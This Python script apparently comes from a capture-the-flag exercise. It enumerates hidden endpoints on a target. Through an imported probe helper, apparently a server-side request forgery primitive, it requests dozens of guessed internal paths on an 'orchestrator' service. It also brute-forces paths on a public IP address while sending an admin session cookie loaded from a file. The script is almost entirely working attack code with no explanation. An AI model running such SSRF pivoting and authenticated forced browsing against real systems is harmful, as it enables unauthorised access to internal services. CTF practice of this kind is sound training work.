import sys,time,json,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
# orchestrator unprobed internals (from killed orch_internal_enum) + new thematic words
orch=["/internal/invite","/internal/invite/accept","/internal/invite/verify","/internal/invite/validate","/internal/verify","/internal/validate","/internal/sign","/internal/backoffice","/internal/room","/internal/decisions","/internal/admin","/internal/health","/internal/config","/internal/render","/internal/flag","/internal/api","/internal/api/flag",
"/_invite","/_internal","/__internal","/_admin","/__admin","/_backoffice","/__backoffice","/_room","/__room","/_decisions","/__decisions",
"/internal-api","/internal_api","/internal-api/invite","/internal-api/invite/accept","/api/internal/invite","/api/internal/room","/api/internal/decisions","/api/internal/flag",
"/invite-service","/invite-service/accept","/invite-service/verify","/renderer/invite","/renderer/room","/renderer/decisions","/renderer/flag","/renderer/config","/renderer/health","/worker/invite","/worker/room","/worker/decisions","/worker/flag",
"/prove","/reach","/attest","/proof","/resolve","/resolution","/resolutions","/summit","/conclave","/tribunal","/trustees","/stewards","/principals","/partners","/founders","/owners","/directorate","/committee","/assembly","/parliament","/senate","/bench","/floor","/bridge","/the-tank","/dispatch","/dispatch-room","/sitroom","/command-room","/operations-room","/council-room","/executive-room","/briefing-room"]
seen=set(); o2=[]
for p in orch:
    if p not in seen: seen.add(p); o2.append(p)
print("== orchestrator",len(o2),"paths ==",flush=True)
def inner(b):
    try:
        j=json.loads(b); return j.get("status"), (j.get("body") or "")[:120].replace("\n"," ")
    except Exception: return None, b[:120]
for p in o2:
    st,b=probe("http://orchestrator:9000"+p)
    ist,body=inner(b)
    if not (ist==404 and "Not Found" in body):
        print("ORCH HIT",p,"outer",st,"inner",ist,repr(body),flush=True)
    time.sleep(0.5)
# edge new words with admin cookie
words=["prove","reach","attest","proof","resolve","resolution","resolutions","summit","conclave","tribunal","trustees","stewards","principals","partners","founders","owners","directorate","committee","assembly","parliament","senate","bench","floor","bridge","tank","the-tank","situation","dispatch","dispatch-room","sitroom","command-room","operations-room","council-room","executive-room","briefing-room"]
epaths=[]
for w in words:
    epaths += ["/"+w,"/api/"+w,"/api/v1/"+w,"/internal/"+w,"/backoffice/"+w,"/admin/"+w]
print("== edge",len(epaths),"paths ==",flush=True)
def eget(p):
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
for p in epaths:
    st,body=eget(p)
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("EDGE HIT",st,p,len(body),body[:200],flush=True)
    time.sleep(0.55)
print("DONE")
